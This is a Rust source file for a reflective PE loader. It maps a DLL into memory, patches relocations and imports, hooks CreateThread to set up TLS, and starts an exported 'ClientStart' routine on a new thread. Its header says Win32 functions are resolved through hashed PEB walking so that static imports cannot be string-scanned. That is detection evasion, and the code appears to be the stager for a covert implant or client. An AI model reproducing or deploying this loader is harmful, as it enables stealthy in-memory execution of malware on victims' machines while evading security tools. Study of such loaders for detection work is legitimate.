//! Reflective PE Loader — maps a DLL entirely in memory and calls DllMain.
//!
//! This loader emulates the Windows OS loader's behavior:
//! 1. Parse PE headers (DOS → NT → Sections)
//! 2. Allocate memory (SizeOfImage)
//! 3. Copy sections to their correct RVAs
//! 4. Apply base relocations (delta patching)
//! 5. Resolve imports via PEB walking
//! 6. Set per-section memory protection
//! 7. Execute TLS callbacks
//! 8. Call DllMain(DLL_PROCESS_ATTACH)
//!
//! All Win32 API calls are resolved dynamically via peb.rs (hash-based)
//! to avoid static imports that could be string-scanned.

use std::ffi::c_void;

// ── PE Constants ──

const IMAGE_DOS_SIGNATURE: u16 = 0x5A4D; // "MZ"
const IMAGE_NT_SIGNATURE: u32 = 0x00004550; // "PE\0\0"
const IMAGE_FILE_DLL: u16 = 0x2000;

// Data directory indices
const IMAGE_DIRECTORY_ENTRY_IMPORT: usize = 1;
const IMAGE_DIRECTORY_ENTRY_BASERELOC: usize = 5;
const IMAGE_DIRECTORY_ENTRY_TLS: usize = 9;

// Relocation types
const IMAGE_REL_BASED_DIR64: u16 = 10;
const IMAGE_REL_BASED_HIGHLOW: u16 = 3;
const IMAGE_REL_BASED_ABSOLUTE: u16 = 0; // Padding, skip

// Section characteristics → memory protection flags
const IMAGE_SCN_MEM_EXECUTE: u32 = 0x20000000;
const IMAGE_SCN_MEM_READ: u32 = 0x40000000;
const IMAGE_SCN_MEM_WRITE: u32 = 0x80000000;

// Memory protection constants
const PAGE_NOACCESS: u32 = 0x01;
const PAGE_READONLY: u32 = 0x02;
const PAGE_READWRITE: u32 = 0x04;
const PAGE_EXECUTE: u32 = 0x10;
const PAGE_EXECUTE_READ: u32 = 0x20;
const PAGE_EXECUTE_READWRITE: u32 = 0x40;

// Memory allocation constants
const MEM_COMMIT: u32 = 0x1000;
const MEM_RESERVE: u32 = 0x2000;
const MEM_RELEASE: u32 = 0x8000;

const DLL_PROCESS_ATTACH: u32 = 1;

// ── Win32 function signatures ──

type FnVirtualAlloc = unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void;
type FnVirtualProtect = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
type FnVirtualFree = unsafe extern "system" fn(*mut c_void, usize, u32) -> i32;
type FnLoadLibraryA = unsafe extern "system" fn(*const u8) -> *mut c_void;
type FnGetProcAddress = unsafe extern "system" fn(*mut c_void, *const u8) -> *mut c_void;
type FnDllMain = unsafe extern "system" fn(*mut c_void, u32, *mut c_void) -> i32;
type FnTlsCallback = unsafe extern "system" fn(*mut c_void, u32, *mut c_void);

type FnCreateThread = unsafe extern "system" fn(
    *mut c_void,
    usize,
    unsafe extern "system" fn(*mut c_void) -> u32,
    *mut c_void,
    u32,
    *mut u32,
) -> *mut c_void;

#[derive(Copy, Clone)]
struct HookContext {
    real_create_thread: FnCreateThread,
    virtual_alloc: FnVirtualAlloc,
    virtual_free: FnVirtualFree,
    dll_base: *mut c_void,
}

static mut HOOK_CONTEXT: Option<HookContext> = None;

fn initialize_tls_for_thread(dll_base: *mut c_void, reason: u32) {
    unsafe {
        let base = dll_base as *mut u8;
        let dos_magic = *(base as *const u16);
        if dos_magic != 0x5A4D {
            return;
        }
        let e_lfanew = *(base.add(0x3C) as *const u32) as usize;
        let nt = base.add(e_lfanew);
        let optional_header = nt.add(24);
        let data_dir_base = optional_header.add(112);
        let tls_dir_rva = *(data_dir_base.add(IMAGE_DIRECTORY_ENTRY_TLS * 8) as *const u32) as usize;
        let tls_dir_size = *(data_dir_base.add(IMAGE_DIRECTORY_ENTRY_TLS * 8 + 4) as *const u32) as usize;

        if tls_dir_rva == 0 || tls_dir_size == 0 {
            return;
        }

        let tls_dir = base.add(tls_dir_rva);
        let start_raw = *(tls_dir.add(0) as *const u64) as usize;
        let end_raw = *(tls_dir.add(8) as *const u64) as usize;
        let address_of_index = *(tls_dir.add(16) as *const u64) as *mut u32;
        let address_of_callbacks = *(tls_dir.add(24) as *const u64) as usize;
        let size_of_zero_fill = *(tls_dir.add(32) as *const u32) as usize;

        let raw_data_size = if end_raw >= start_raw { end_raw - start_raw } else { 0 };
        let tls_size = raw_data_size + size_of_zero_fill;

        if tls_size > 0 {
            // Allocate TLS block for the thread
            let layout = std::alloc::Layout::from_size_align(tls_size, 8).unwrap();
            let tls_block = std::alloc::alloc_zeroed(layout);
            if !tls_block.is_null() {
                if raw_data_size > 0 {
                    std::ptr::copy_nonoverlapping(start_raw as *const u8, tls_block, raw_data_size);
                }

                // Read PEB to count modules with TLS to find the next index and size of array
                let mut peb: u64 = 0;
                std::arch::asm!(
                    "mov {}, gs:[0x60]",
                    out(reg) peb,
                    options(pure, nomem, nostack)
                );

                let ldr = *(peb as *const u64).add(0x18 / 8);
                let mut entry = *(ldr as *const u64).add(0x10 / 8); // InLoadOrderModuleList
                let mut tls_modules_count = 0;

                while entry != ldr.wrapping_add(0x10) {
                    let mod_base = *(entry as *const u64).add(0x30 / 8) as *const u8;
                    if !mod_base.is_null() {
                        let mod_dos_magic = *(mod_base as *const u16);
                        if mod_dos_magic == 0x5A4D {
                            let mod_e_lfanew = *(mod_base.add(0x3C) as *const u32) as usize;
                            let mod_nt = mod_base.add(mod_e_lfanew);
                            let mod_optional_header = mod_nt.add(24);
                            let mod_data_dir_base = mod_optional_header.add(112);
                            let mod_tls_dir_rva = *(mod_data_dir_base.add(IMAGE_DIRECTORY_ENTRY_TLS * 8) as *const u32) as usize;
                            let mod_tls_dir_size = *(mod_data_dir_base.add(IMAGE_DIRECTORY_ENTRY_TLS * 8 + 4) as *const u32) as usize;
                            if mod_tls_dir_rva != 0 && mod_tls_dir_size != 0 {
                                tls_modules_count += 1;
                            }
                        }
                    }
                    entry = *(entry as *const u64); // next Flink
                }

                // We read the ThreadLocalStoragePointer array from TEB
                let mut old_tls_array: *mut *mut c_void = std::ptr::null_mut();
                std::arch::asm!("mov {}, gs:[0x58]", out(reg) old_tls_array);

                // We allocate a new TLS array of size tls_modules_count + 16 (for expansion safety)
                let new_array_size = tls_modules_count + 16;
                let new_array_layout = std::alloc::Layout::from_size_align(
                    new_array_size * std::mem::size_of::<*mut c_void>(),
                    8
                ).unwrap();
                let new_tls_array = std::alloc::alloc_zeroed(new_array_layout) as *mut *mut c_void;

                if !new_tls_array.is_null() {
                    if !old_tls_array.is_null() && tls_modules_count > 0 {
                        std::ptr::copy_nonoverlapping(old_tls_array, new_tls_array, tls_modules_count);
                    }

                    // The assigned index for our reflectively loaded DLL
                    let assigned_index = tls_modules_count;

                    // Put the new TLS block into the array
                    *new_tls_array.add(assigned_index) = tls_block as *mut c_void;

                    // Update ThreadLocalStoragePointer in TEB
                    std::arch::asm!("mov gs:[0x58], {}", in(reg) new_tls_array);

                    // Write the TLS index to the DLL's index variable
                    if reason == 1 && !address_of_index.is_null() {
                        *address_of_index = assigned_index as u32;
                    }
                }
            }
        }

        // Execute TLS callbacks
        if address_of_callbacks != 0 {
            let mut callback_ptr = address_of_callbacks as *const *const c_void;
            while !(*callback_ptr).is_null() {
                let callback: FnTlsCallback = std::mem::transmute(*callback_ptr);
                callback(base as *mut c_void, reason, std::ptr::null_mut());
                callback_ptr = callback_ptr.add(1);
            }
        }
    }
}

#[repr(C)]
struct WrappedThreadParams {
    real_start_address: unsafe extern "system" fn(*mut c_void) -> u32,
    real_parameter: *mut c_void,
}

unsafe extern "system" fn wrapped_thread_entry(param: *mut c_void) -> u32 {
    unsafe {
        let params = param as *mut WrappedThreadParams;
        let real_start = (*params).real_start_address;
        let real_param = (*params).real_parameter;

        let ctx = HOOK_CONTEXT.unwrap();

        // 1. Initialize TLS for this thread
        initialize_tls_for_thread(ctx.dll_base, 2 /* DLL_THREAD_ATTACH */);

        // 2. Free the parameters struct
        (ctx.virtual_free)(param, 0, MEM_RELEASE);

        // 3. Run the real thread function
        real_start(real_param)
    }
}

#[allow(non_snake_case)]
unsafe extern "system" fn HookedCreateThread(
    lp_thread_attributes: *mut c_void,
    dw_stack_size: usize,
    lp_start_address: unsafe extern "system" fn(*mut c_void) -> u32,
    lp_parameter: *mut c_void,
    dw_creation_flags: u32,
    lp_thread_id: *mut u32,
) -> *mut c_void {
    unsafe {
        let ctx = HOOK_CONTEXT.unwrap();

        // Allocate parameters struct on the heap
        let params_ptr = (ctx.virtual_alloc)(
            std::ptr::null_mut(),
            std::mem::size_of::<WrappedThreadParams>(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        ) as *mut WrappedThreadParams;

        if params_ptr.is_null() {
            // Fallback to calling the original CreateThread without TLS hooking if allocation fails
            return (ctx.real_create_thread)(
                lp_thread_attributes,
                dw_stack_size,
                lp_start_address,
                lp_parameter,
                dw_creation_flags,
                lp_thread_id,
            );
        }

        (*params_ptr).real_start_address = lp_start_address;
        (*params_ptr).real_parameter = lp_parameter;

        (ctx.real_create_thread)(
            lp_thread_attributes,
            dw_stack_size,
            wrapped_thread_entry,
            params_ptr as *mut c_void,
            dw_creation_flags,
            lp_thread_id,
        )
    }
}

/// Resolved Win32 functions needed by the loader
struct LoaderApi {
    virtual_alloc: FnVirtualAlloc,
    virtual_protect: FnVirtualProtect,
    #[allow(dead_code)]
    virtual_free: FnVirtualFree,
    load_library_a: FnLoadLibraryA,
    get_proc_address: FnGetProcAddress,
}

impl LoaderApi {
    /// Resolve all needed Win32 functions via PEB walking.
    unsafe fn resolve() -> Result<Self, &'static str> {
        let kernel32_wide: [u16; 13] = [
            'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
            '3' as u16, '2' as u16, '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
        ];
        let k32_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernel32_wide);
        let k32 = unsafe { crate::peb::get_module_handle(k32_hash) };
        if k32.is_null() {
            return Err("Failed to find kernel32.dll");
        }

        let va = unsafe { crate::peb::get_proc_address(k32, crate::peb::djb2_hash(b"VirtualAlloc")) };
        let vp = unsafe { crate::peb::get_proc_address(k32, crate::peb::djb2_hash(b"VirtualProtect")) };
        let vf = unsafe { crate::peb::get_proc_address(k32, crate::peb::djb2_hash(b"VirtualFree")) };
        let ll = unsafe { crate::peb::get_proc_address(k32, crate::peb::djb2_hash(b"LoadLibraryA")) };
        let gpa = unsafe { crate::peb::get_proc_address(k32, crate::peb::djb2_hash(b"GetProcAddress")) };

        if va.is_null() || vp.is_null() || vf.is_null() || ll.is_null() || gpa.is_null() {
            return Err("Failed to resolve loader API functions");
        }

        Ok(LoaderApi {
            virtual_alloc: unsafe { std::mem::transmute(va) },
            virtual_protect: unsafe { std::mem::transmute(vp) },
            virtual_free: unsafe { std::mem::transmute(vf) },
            load_library_a: unsafe { std::mem::transmute(ll) },
            get_proc_address: unsafe { std::mem::transmute(gpa) },
        })
    }
}

// ── PE Header Accessors ──

/// Read a u16 at the given offset from base
unsafe fn read_u16(base: *const u8, offset: usize) -> u16 {
    unsafe { *(base.add(offset) as *const u16) }
}

/// Read a u32 at the given offset from base
unsafe fn read_u32(base: *const u8, offset: usize) -> u32 {
    unsafe { *(base.add(offset) as *const u32) }
}

/// Read a u64 at the given offset from base
unsafe fn read_u64(base: *const u8, offset: usize) -> u64 {
    unsafe { *(base.add(offset) as *const u64) }
}

/// Get NT headers offset from the PE buffer
unsafe fn get_nt_headers(pe: *const u8) -> Result<*const u8, &'static str> {
    let dos_magic = unsafe { read_u16(pe, 0) };
    if dos_magic != IMAGE_DOS_SIGNATURE {
        return Err("Invalid DOS signature");
    }

    let e_lfanew = unsafe { read_u32(pe, 0x3C) } as usize;
    let nt = unsafe { pe.add(e_lfanew) };
    let nt_sig = unsafe { read_u32(nt, 0) };
    if nt_sig != IMAGE_NT_SIGNATURE {
        return Err("Invalid NT signature");
    }

    Ok(nt)
}

/// Convert section characteristics to VirtualProtect flags
fn characteristics_to_protection(chars: u32) -> u32 {
    let exec = chars & IMAGE_SCN_MEM_EXECUTE != 0;
    let read = chars & IMAGE_SCN_MEM_READ != 0;
    let write = chars & IMAGE_SCN_MEM_WRITE != 0;

    match (exec, read, write) {
        (true, true, true) => PAGE_EXECUTE_READWRITE,
        (true, true, false) => PAGE_EXECUTE_READ,
        (true, false, _) => PAGE_EXECUTE,
        (false, true, true) => PAGE_READWRITE,
        (false, true, false) => PAGE_READONLY,
        _ => PAGE_NOACCESS,
    }
}

// ── Main Loader ──

/// Reflectively load a PE DLL from a raw byte buffer.
///
/// # Safety
/// This function performs raw memory manipulation and calls into dynamically
/// resolved Win32 APIs. The caller must ensure `pe_bytes` contains a valid
/// PE DLL image.
///
/// # Returns
/// The base address of the loaded image on success.
pub unsafe fn reflective_load(pe_bytes: &[u8]) -> Result<*mut u8, &'static str> {
    let pe = pe_bytes.as_ptr();

    // ── 0. Validate PE ──
    let nt = unsafe { get_nt_headers(pe)? };

    // File header is at NT+4, Optional header at NT+24
    let file_header = unsafe { nt.add(4) };
    let characteristics = unsafe { read_u16(file_header, 18) };
    if characteristics & IMAGE_FILE_DLL == 0 {
        return Err("PE is not a DLL");
    }

    let optional_header = unsafe { nt.add(24) };
    let magic = unsafe { read_u16(optional_header, 0) };
    if magic != 0x20B {
        return Err("Not a PE32+ (x64) image");
    }

    let size_of_image = unsafe { read_u32(optional_header, 56) } as usize;
    let _entry_point_rva = unsafe { read_u32(optional_header, 16) } as usize;
    let image_base_preferred = unsafe { read_u64(optional_header, 24) };
    let section_alignment = unsafe { read_u32(optional_header, 32) } as usize;
    let number_of_sections = unsafe { read_u16(file_header, 2) } as usize;
    let size_of_optional_header = unsafe { read_u16(file_header, 16) } as usize;

    // Data directories start at optional_header + 112 (for PE32+)
    let data_dir_base = unsafe { optional_header.add(112) };

    // Resolve APIs
    let api = unsafe { LoaderApi::resolve()? };

    // ── 1. Allocate memory ──
    let base = unsafe {
        (api.virtual_alloc)(
            std::ptr::null_mut(),
            size_of_image,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        ) as *mut u8
    };

    if base.is_null() {
        return Err("VirtualAlloc failed for PE image");
    }

    debug_print!("PE allocated at {:p}, size: 0x{:X}", base, size_of_image);

    // ── 2. Copy headers ──
    let size_of_headers = unsafe { read_u32(optional_header, 60) } as usize;
    unsafe {
        std::ptr::copy_nonoverlapping(pe, base, size_of_headers);
    }

    // ── 3. Copy sections ──
    let first_section = unsafe { file_header.add(20 + size_of_optional_header) };

    for i in 0..number_of_sections {
        let section = unsafe { first_section.add(i * 40) };
        let virtual_size = unsafe { read_u32(section, 8) } as usize;
        let virtual_address = unsafe { read_u32(section, 12) } as usize;
        let size_of_raw_data = unsafe { read_u32(section, 16) } as usize;
        let pointer_to_raw_data = unsafe { read_u32(section, 20) } as usize;

        if size_of_raw_data == 0 {
            // BSS section — already zeroed by VirtualAlloc
            continue;
        }

        let copy_size = size_of_raw_data.min(virtual_size);
        if pointer_to_raw_data + copy_size > pe_bytes.len() {
            return Err("Section extends beyond PE buffer");
        }

        unsafe {
            std::ptr::copy_nonoverlapping(
                pe.add(pointer_to_raw_data),
                base.add(virtual_address),
                copy_size,
            );
        }
    }

    debug_print!("Sections copied: {}", number_of_sections);

    // ── 4. Apply base relocations ──
    let delta = base as i64 - image_base_preferred as i64;

    let reloc_dir_rva = unsafe { read_u32(data_dir_base, IMAGE_DIRECTORY_ENTRY_BASERELOC as usize * 8) } as usize;
    let reloc_dir_size = unsafe { read_u32(data_dir_base, IMAGE_DIRECTORY_ENTRY_BASERELOC as usize * 8 + 4) } as usize;

    if reloc_dir_rva != 0 && reloc_dir_size != 0 && delta != 0 {
        let mut offset = 0usize;
        while offset < reloc_dir_size {
            let block = unsafe { base.add(reloc_dir_rva + offset) };
            let page_rva = unsafe { read_u32(block, 0) } as usize;
            let block_size = unsafe { read_u32(block, 4) } as usize;

            if block_size == 0 {
                break;
            }

            let entry_count = (block_size - 8) / 2;
            for j in 0..entry_count {
                let entry = unsafe { read_u16(block, 8 + j * 2) };
                let reloc_type = entry >> 12;
                let reloc_offset = (entry & 0x0FFF) as usize;

                match reloc_type {
                    IMAGE_REL_BASED_DIR64 => {
                        let patch_addr = unsafe { base.add(page_rva + reloc_offset) as *mut u64 };
                        unsafe {
                            *patch_addr = (*patch_addr as i64 + delta) as u64;
                        }
                    }
                    IMAGE_REL_BASED_HIGHLOW => {
                        let patch_addr = unsafe { base.add(page_rva + reloc_offset) as *mut u32 };
                        unsafe {
                            *patch_addr = (*patch_addr as i64 + delta) as u32;
                        }
                    }
                    IMAGE_REL_BASED_ABSOLUTE => {
                        // Padding entry, skip
                    }
                    _ => {
                        // Unknown relocation type — skip
                    }
                }
            }
            offset += block_size;
        }
        debug_print!("Relocations applied (delta: 0x{:X})", delta);
    } else if delta != 0 && reloc_dir_rva == 0 {
        return Err("PE needs relocation but has no reloc table");
    }

    // ── 5. Resolve imports ──
    // Uses the real GetProcAddress for reliability — it handles forwarded exports
    // (e.g. kernel32!HeapAlloc → ntdll!RtlAllocateHeap), ordinal imports, and
    // all other edge cases that our PEB hash-based lookup cannot.
    let import_dir_rva = unsafe { read_u32(data_dir_base, IMAGE_DIRECTORY_ENTRY_IMPORT as usize * 8) } as usize;
    let import_dir_size = unsafe { read_u32(data_dir_base, IMAGE_DIRECTORY_ENTRY_IMPORT as usize * 8 + 4) } as usize;

    if import_dir_rva != 0 && import_dir_size != 0 {
        let mut import_desc = unsafe { base.add(import_dir_rva) };

        loop {
            let name_rva = unsafe { read_u32(import_desc, 12) } as usize;
            if name_rva == 0 {
                break; // End of import descriptors
            }

            // Get DLL name (already null-terminated in the PE image)
            let dll_name_ptr = unsafe { base.add(name_rva) };

            // Load the DLL — LoadLibraryA returns existing handle if already loaded
            let dll_handle = unsafe { (api.load_library_a)(dll_name_ptr) };
            if dll_handle.is_null() {
                // Read name for debug output
                let mut dll_name_len = 0;
                unsafe { while *dll_name_ptr.add(dll_name_len) != 0 { dll_name_len += 1; } }
                debug_print!("Failed to load import DLL");
                return Err("Failed to load import DLL");
            }

            // Walk the thunk arrays
            let original_first_thunk_rva = unsafe { read_u32(import_desc, 0) } as usize;
            let first_thunk_rva = unsafe { read_u32(import_desc, 16) } as usize;

            let lookup_table = if original_first_thunk_rva != 0 {
                original_first_thunk_rva
            } else {
                first_thunk_rva
            };

            let mut thunk_idx = 0usize;
            loop {
                let lookup_entry = unsafe { read_u64(base.add(lookup_table), thunk_idx * 8) };
                if lookup_entry == 0 {
                    break;
                }

                let func_addr: *mut c_void;

                if lookup_entry & (1u64 << 63) != 0 {
                    // Import by ordinal — pass ordinal as LPCSTR (low word)
                    let ordinal = (lookup_entry & 0xFFFF) as usize;
                    func_addr = unsafe { (api.get_proc_address)(dll_handle, ordinal as *const u8) };
                } else {
                    // Import by name — pointer to IMAGE_IMPORT_BY_NAME (Hint + Name)
                    let hint_name_rva = (lookup_entry & 0x7FFFFFFF) as usize;
                    // +2 skips the Hint (u16), giving us the null-terminated function name
                    let func_name_ptr = unsafe { base.add(hint_name_rva + 2) };
                    func_addr = unsafe { (api.get_proc_address)(dll_handle, func_name_ptr) };
                }

                if func_addr.is_null() {
                    debug_print!("Warning: failed to resolve import at thunk {}", thunk_idx);
                }

                // Redirect CreateThread calls to our hook
                let mut resolved_addr = func_addr;
                if lookup_entry & (1u64 << 63) == 0 {
                    let hint_name_rva = (lookup_entry & 0x7FFFFFFF) as usize;
                    let func_name_ptr = unsafe { base.add(hint_name_rva + 2) };
                    
                    let mut len = 0;
                    unsafe { while *func_name_ptr.add(len) != 0 { len += 1; } }
                    let func_name = unsafe { std::slice::from_raw_parts(func_name_ptr, len) };

                    let mut dll_name_len = 0;
                    unsafe { while *dll_name_ptr.add(dll_name_len) != 0 { dll_name_len += 1; } }
                    let dll_name = unsafe { std::slice::from_raw_parts(dll_name_ptr, dll_name_len) };

                    if func_name == b"CreateThread" && dll_name.eq_ignore_ascii_case(b"kernel32.dll") {
                        resolved_addr = HookedCreateThread as *mut c_void;
                        debug_print!("Redirecting CreateThread import to HookedCreateThread");
                    }
                }

                // Write the resolved address into the IAT
                let iat_entry = unsafe { base.add(first_thunk_rva + thunk_idx * 8) as *mut u64 };
                unsafe {
                    *iat_entry = resolved_addr as u64;
                }

                thunk_idx += 1;
            }

            import_desc = unsafe { import_desc.add(20) }; // sizeof(IMAGE_IMPORT_DESCRIPTOR) = 20
        }
        debug_print!("Imports resolved");
    }

    // ── 6. Set section memory protections ──
    for i in 0..number_of_sections {
        let section = unsafe { first_section.add(i * 40) };
        let virtual_address = unsafe { read_u32(section, 12) } as usize;
        let virtual_size = unsafe { read_u32(section, 8) } as usize;
        let characteristics = unsafe { read_u32(section, 36) };

        // Align size up to section alignment
        let aligned_size = if section_alignment > 0 {
            (virtual_size + section_alignment - 1) & !(section_alignment - 1)
        } else {
            virtual_size
        };

        if aligned_size == 0 {
            continue;
        }

        let protection = characteristics_to_protection(characteristics);
        let mut old_protect: u32 = 0;
        unsafe {
            (api.virtual_protect)(
                base.add(virtual_address) as *mut c_void,
                aligned_size,
                protection,
                &mut old_protect,
            );
        }
    }

    debug_print!("Section protections set");

    // ── 7. Skip TLS callbacks ──
    // Rust's TLS callbacks trigger the "System allocator may not use TLS with
    // destructors" abort when called in a reflective loading context. Skipping
    // them is safe — Rust's runtime will lazily initialize TLS on first access
    // when ClientStart runs on a fresh thread.
    debug_print!("Skipping TLS callbacks (Rust reflective load)");

    // ── 8. Skip DllMain ──
    // DllMain would also trigger TLS restrictions. We don't need it because
    // we pass the DLL base address directly to ClientStart via the thread parameter.
    debug_print!("Skipping DllMain (Rust reflective load)");

    // ── 9. Launch ClientStart on a new OS thread via CreateThread ──
    // A fresh thread doesn't have the DLL initialization context, so Rust's
    // full runtime (TLS, allocator, tracing) works without restrictions.
    let start_hash = crate::peb::djb2_hash(b"ClientStart");
    let start_addr = unsafe { crate::peb::get_proc_address(base as *mut c_void, start_hash) };
    if start_addr.is_null() {
        return Err("ClientStart export not found in DLL");
    }
    debug_print!("Found ClientStart at {:p}", start_addr);

    // Resolve CreateThread from kernel32
    let kernel32_wide: [u16; 13] = [
        'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
        '3' as u16, '2' as u16, '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
    ];
    let k32_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernel32_wide);
    let k32 = unsafe { crate::peb::get_module_handle(k32_hash) };
    let create_thread_addr = unsafe { crate::peb::get_proc_address(k32, crate::peb::djb2_hash(b"CreateThread")) };
    if create_thread_addr.is_null() {
        return Err("Failed to resolve CreateThread");
    }

    let create_thread: FnCreateThread = unsafe { std::mem::transmute(create_thread_addr) };

    // Set up HOOK_CONTEXT for intercepting Thread Spawning
    unsafe {
        HOOK_CONTEXT = Some(HookContext {
            real_create_thread: create_thread,
            virtual_alloc: api.virtual_alloc,
            virtual_free: api.virtual_free,
            dll_base: base as *mut c_void,
        });
    }

    // We use a trampoline that:
    // 1. Stores the DLL base address (passed as lpParameter)
    // 2. Calls ClientStart
    //
    // But since ClientStart is `extern "C" fn()` and CreateThread expects
    // `extern "system" fn(*mut c_void) -> u32`, we need a wrapper.
    // We store both the base and ClientStart address in a small struct.

    // Allocate a small block for passing both addresses to the thread
    #[repr(C)]
    struct ThreadParams {
        dll_base: *mut c_void,
        client_start: *mut c_void,
    }

    // Use VirtualAlloc for the param block (it will live forever since client runs forever)
    let params_ptr = unsafe {
        (api.virtual_alloc)(
            std::ptr::null_mut(),
            std::mem::size_of::<ThreadParams>(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        ) as *mut ThreadParams
    };

    if params_ptr.is_null() {
        return Err("Failed to allocate thread params");
    }

    unsafe {
        (*params_ptr).dll_base = base as *mut c_void;
        (*params_ptr).client_start = start_addr;
    }

    // Thread entry: calls ClientStart(dll_base)
    unsafe extern "system" fn thread_entry(param: *mut c_void) -> u32 {
        unsafe {
            let params = param as *const ThreadParams;

            #[repr(C)]
            struct ThreadParams {
                dll_base: *mut c_void,
                client_start: *mut c_void,
            }

            let dll_base = (*params).dll_base;
            let client_start_ptr = (*params).client_start;

            // Initialize TLS for the main thread
            initialize_tls_for_thread(dll_base, 1 /* DLL_PROCESS_ATTACH */);

            type FnClientStart = unsafe extern "C" fn(*mut c_void);
            let client_start: FnClientStart = std::mem::transmute(client_start_ptr);
            client_start(dll_base);
        }
        0
    }

    let thread_handle = unsafe {
        create_thread(
            std::ptr::null_mut(), // default security
            0,                    // default stack size
            thread_entry,         // thread function
            params_ptr as *mut c_void, // parameter
            0,                    // run immediately
            std::ptr::null_mut(), // don't need thread id
        )
    };

    if thread_handle.is_null() {
        return Err("CreateThread failed for ClientStart");
    }

    debug_print!("ClientStart thread created successfully");

    Ok(base)
}
